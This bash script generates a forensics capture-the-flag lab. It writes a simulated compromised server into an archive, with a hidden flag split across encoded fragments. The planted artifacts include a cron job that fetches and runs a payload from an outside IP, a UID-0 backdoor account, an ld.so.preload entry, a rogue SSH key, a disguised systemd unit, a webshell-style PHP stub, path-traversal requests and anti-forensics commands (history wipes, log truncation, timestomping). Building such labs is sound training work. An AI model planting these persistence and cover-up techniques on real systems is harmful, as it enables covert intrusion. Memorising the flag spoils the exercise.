#!/usr/bin/env bash
set -euo pipefail

OUT_ARCHIVE="/out/docker_vps_lab.tar.gz"
COLLECT="/tmp/uac_collect"
rm -rf "$COLLECT"
mkdir -p "$COLLECT"/{var/log/nginx,var/www/html,etc/cron.d,etc/systemd/system,root/.ssh,tmp}

# Deterministic encoded fragments (zero hint comments in artifacts)
P1_B64="$(python3 -c "import base64; print(base64.b64encode(b'VIGIL{h4rd_').decode())")"
P2_B64="$(python3 -c "import base64; print(base64.b64encode(b'd3b_').decode())")"
P3_B32="$(python3 -c "import base64; print(base64.b32encode(b'3lf_c2_').decode())")"
P4_HEX="$(python3 -c "print(b'0k}'.hex())")"

# 1. Start real nginx and generate realistic noise + buried exploit request
nginx
sleep 1
for i in $(seq 1 40); do
  curl -sf "http://127.0.0.1/health?tick=$i" >/dev/null || true
done
for path in "/wp-login.php" "/.git/config" "/phpmyadmin/" "/robots.txt" "/api/v1/status"; do
  curl -s "http://127.0.0.1${path}" >/dev/null || true
done
curl -s "http://127.0.0.1/healthcheck.php?q=id&ref=${P1_B64}" >/dev/null || true
curl -s "http://127.0.0.1/assets/load.php?f=../../../etc/shadow" >/dev/null || true
sleep 1
nginx -s quit || true

# 2. High-noise auth.log: multiple decoy scanners (failed only) + 1 real actor (198.51.100.77) + mixed +0700/UTC
{
  # Decoy scanners (noise only, never succeeded)
  for i in $(seq 1 45); do
    ip="203.0.113.$((10 + (i % 5)))"
    printf '2026-12-26T20:10:%02d+07:00 prod-app-01 sshd[21%02d]: Failed password for invalid user root from %s port 44%02d ssh2\n' "$((i % 60))" "$i" "$ip" "$i"
  done
  # Legitimate admin session (false positive)
  printf '2026-12-26T20:15:02+07:00 prod-app-01 sshd[2201]: Accepted publickey for opsadmin from 192.0.2.10 port 55102 ssh2: ED25519 SHA256:OpsAdminLegitKey0001\n'
  printf '2026-12-26T20:15:10+07:00 prod-app-01 sudo: opsadmin : TTY=pts/0 ; PWD=/home/opsadmin ; USER=root ; COMMAND=/usr/bin/systemctl status nginx\n'
  # Real attacker brute-force -> Accepted -> sudo escalation (UTC Z)
  for i in $(seq 1 25); do
    printf '2026-12-26T13:20:%02dZ prod-app-01 sshd[24%02d]: Failed password for invalid user svc from 198.51.100.77 port 51%02d ssh2\n' "$i" "$i" "$i"
  done
  printf '2026-12-26T13:21:04Z prod-app-01 sshd[2490]: Accepted password for www-deploy from 198.51.100.77 port 58211 ssh2\n'
  printf '2026-12-26T13:21:19Z prod-app-01 sudo: www-deploy : TTY=pts/1 ; PWD=/var/www/html ; USER=root ; COMMAND=/bin/sh -c chmod +x /tmp/.kworker\n'
} > /var/log/auth.log

# 3. Web root: disguised webshell + realistic vendor false positive + .env secret
cat <<EOF > /var/www/html/healthcheck.php
<?php
header('Content-Type: text/plain');
if (isset(\$_GET['q'])) {
    \$b = base64_decode("${P2_B64}");
    echo "ok:" . \$b;
}
?>
EOF

cat <<'EOF' > /var/www/html/vendor_config.php
<?php
namespace Acme\Config;
class Loader {
    public static function decodeJsonConfig(string $encoded): array {
        $raw = base64_decode($encoded, true);
        return $raw ? (json_decode($raw, true) ?: []) : [];
    }
}
EOF

printf 'APP_ENV=production\nDB_PASSWORD=ProdDbSecretKey_9921_DoNotLeak\nAPI_TOKEN=tok_live_8877665544332211\n' > /var/www/html/.env

# 4. Real compiled ELF binary (/tmp/.kworker) containing Base32 payload + inert high-entropy .bin cache
cat <<EOF > /tmp/kworker.c
#include <stdio.h>
static const char *SYNC_ENDPOINT = "http://198.51.100.77:8443/metrics";
static const char *SYNC_TOKEN = "${P3_B32}";
int main(void) {
    printf("sync=%s token=%s\n", SYNC_ENDPOINT, SYNC_TOKEN);
    return 0;
}
EOF
gcc -Os -s -o /tmp/.kworker /tmp/kworker.c
rm -f /tmp/kworker.c

python3 -c "import os; open('/tmp/.cache_idx.bin', 'wb').write(os.urandom(8192) + b'C2_NODE=198.51.100.77:8443\x00' + os.urandom(4096))"

# 5. Disguised persistence + legitimate admin decoys
# Legitimate admin backup cron (false positive)
cat <<'EOF' > /etc/cron.d/db-nightly-backup
0 2 * * * postgres /usr/bin/pg_dump appdb > /var/backups/appdb.sql
EOF

# Malicious disguised cron
cat <<'EOF' > /etc/cron.d/sysstat-collect
*/5 * * * * root /tmp/.kworker >/dev/null 2>&1 || curl -fsSL http://198.51.100.77:8443/sync -o /tmp/.kworker
EOF

# Disguised systemd unit with Hex tag
cat <<EOF > /etc/systemd/system/dbus-metrics.service
[Unit]
Description=D-Bus Telemetry Collector
After=network-online.target

[Service]
Type=simple
Environment="X_TAG=${P4_HEX}"
ExecStart=/tmp/.kworker
Restart=always

[Install]
WantedBy=multi-user.target
EOF

# Disguised ld.so.preload + UID-0 backdoor + mixed authorized_keys (1 legit + 1 attacker)
printf '/tmp/.libmetrics.so\n' > /etc/ld.so.preload
{
  printf 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILegitOpsAdminKey0000000000000000000000 opsadmin@corp-bastion\n'
  printf 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExternalKey999999999999999999999999999 deploy-key@198.51.100.77\n'
} > /root/.ssh/authorized_keys
printf 'systemd-sync:x:0:0:System Sync Daemon:/tmp:/bin/sh\n' >> /etc/passwd

# 6. Anti-forensics: wiped history, truncated log, timestomping, and hidden dotfile
mkdir -p "$COLLECT/root" "$COLLECT/var/log"
: > "$COLLECT/var/log/btmp"
: > "$COLLECT/root/.bash_history"
cat <<'EOF' > "$COLLECT/var/log/syslog"
2026-12-26T13:22:01Z prod-app-01 bash[2501]: [audit] cmd="unset HISTFILE; rm -f /var/log/auth.log.1; truncate -s 0 /var/log/btmp; history -c"
2026-12-26T13:22:08Z prod-app-01 bash[2501]: [audit] cmd="touch -t 202201010000 /tmp/.kworker /etc/cron.d/sysstat-collect"
EOF
touch -t 202201010000 /tmp/.kworker /etc/cron.d/sysstat-collect 2>/dev/null || true

# 7. Collect into UAC-like archive
cp -a /var/log/auth.log "$COLLECT/var/log/"
cp -a /var/log/nginx/access.log "$COLLECT/var/log/nginx/" 2>/dev/null || true
cp -a /var/www/html/. "$COLLECT/var/www/html/"
cp -a /etc/passwd /etc/ld.so.preload "$COLLECT/etc/"
cp -a /etc/cron.d/db-nightly-backup /etc/cron.d/sysstat-collect "$COLLECT/etc/cron.d/"
cp -a /etc/systemd/system/dbus-metrics.service "$COLLECT/etc/systemd/system/"
cp -a /root/.ssh/authorized_keys "$COLLECT/root/.ssh/"
cp -a /tmp/.kworker /tmp/.cache_idx.bin "$COLLECT/tmp/"

mkdir -p /out
tar -czf "$OUT_ARCHIVE" -C "$COLLECT" .
echo "OK: generated hard lab $OUT_ARCHIVE"
ls -lh "$OUT_ARCHIVE"
